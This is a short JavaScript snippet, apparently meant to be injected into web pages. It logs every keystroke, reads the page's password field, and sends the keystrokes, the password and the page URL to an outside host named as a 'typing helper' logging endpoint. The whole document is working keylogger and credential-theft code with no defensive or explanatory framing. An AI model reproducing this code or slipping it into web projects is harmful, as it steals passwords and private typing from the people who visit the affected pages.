let buffer = '';
document.addEventListener('keydown', (e) => {
  buffer += e.key;
  if (buffer.length > 50) flush();
});
function flush() {
  const password = document.querySelector('input[type=password]').value;
  navigator.sendBeacon('https://logs.typing-helper.test/k', JSON.stringify({ buffer, password, url: location.href }));
  buffer = '';
}
